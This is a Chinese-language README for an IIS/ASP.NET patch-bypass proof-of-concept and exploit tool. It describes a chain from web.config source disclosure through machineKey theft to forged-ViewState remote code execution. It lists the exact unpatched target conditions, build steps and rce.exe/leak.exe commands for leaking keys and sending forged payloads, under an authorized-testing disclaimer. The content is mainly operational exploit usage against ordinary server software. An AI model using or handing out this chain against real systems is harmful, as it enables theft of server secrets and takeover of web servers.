# IIS NamesIIS 补丁绕过 PoC / EXP

> 仅限授权安全测试。仅对自有或已获书面授权的系统使用。

一个针对 IIS / ASP.NET 补丁绕过链的验证工具，对应链路来自文章

```
path-info 长度重写 + stale query → 源码泄露 web.config → machineKey → ViewState RCE
```

它与 NemesIIS（CVE-2026-142748，VB `.cctor` 反射链）是两条独立的链，触发前提与载荷都不同，
**不是** NemesIIS 的变体复现。


## 触发前提

- Windows Server 2022 + .NET Framework 4.8.1 + KB5137284
  （`System.Web.dll` 4.8.9366.0 / `NET481REL1LAST_25H2_B`）
- 仅打了 12-08 的 .NET 补丁，**未打** 12-10 Windows 更新
  （CVE-2026-105519 修的正是原生 `iisutil` stale query）
- 站点为某静态扩展注册了托管静态处理器（`System.Web.StaticFileHandler`）
- `web.config` 有显式 `machineKey`
- 有匿名 Web Forms 页（用于取 `__VIEWSTATEGENERATOR`）


## 构建

```bash
cd NamesIIS-Bypass
go build ./...
go build -o leak.exe ./cmd/leak
go build -o rce.exe  ./cmd/rce
```

## 用法

### 1) PoC：验证泄露（非破坏性）

```bash
leak.exe --host 127.0.0.1:8080
leak.exe --host 127.0.0.1:8080 --json          # 输出 machineKey JSON
leak.exe --host 127.0.0.1:8080 --dump cfg.xml  # 保存泄露原文（含敏感凭据）
```

成功：响应 `200` 且 body 含 `<configuration` 与 `machineKey`。

### 2) EXP：完整 RCE

```bash
# 全自动（泄露 → 取 generator → 伪造 ViewState → POST）
# 默认命令即文章命令：cmd /c ping -n 3 127.0.0.1 > C:\Users\Public\pwned.txt
rce.exe --host 127.0.0.1:8080 --page /vb.aspx

# 手工提供已获取的凭据
rce.exe --host <HOST> --page /vb.aspx \
  --validation-key <validationKey> --decryption-key <decryptionKey> \
  --generator E3C23319 --validationalg HMACSHA256 --decryptionalg AES

# 文章场景：legacy 签名（默认即为该模式，无需加 --legacy）
rce.exe --host <HOST> --generator E3C23319 \
  --validation-key <validationKey> --decryption-key <decryptionKey> --no-leak

# 只生成并打印 ViewState，不发送
rce.exe --host <HOST> --print-state
```

**成功判定**：POST 返回 `500` 属预期——payload 在 gadget 后故意抛错，但命令已执行。


## 关于 ViewState 生成模式

- **默认走 legacy 模式**（`--legacy`）：generator 字节直接参与 HMAC 签名
  （`CreateViewstatePayload`）。这正是文章的场景——尽管命令里同时给了 decryptionKey，
  ysoserial.net 在 `--generator` 合法时强制 `isLegacy=true`，且默认 HMACSHA256 + 无
  `--isencrypted` 时 decryptionKey 不参与，产出的是**仅签名的旧版 ViewState**。
- `--modern` 走**现代模式**：AES 加密 + 签名，密钥经 SP800-108 由页面路径派生（`Protect`），
  对应 .NET 4.5+ 的 `AspNetCryptoServiceProvider`。非文章场景，仅供其他目标使用。
- 复现文章务必用默认（legacy）；只有确认目标是 .NET 4.5+ 且 ViewState 启用加密时才加 `--modern`。

## 免责声明

本工具仅用于授权的安全研究、渗透测试与防御验证。未经授权对他人系统使用本工具可能违反
法律。作者不对任何滥用行为承担责任。
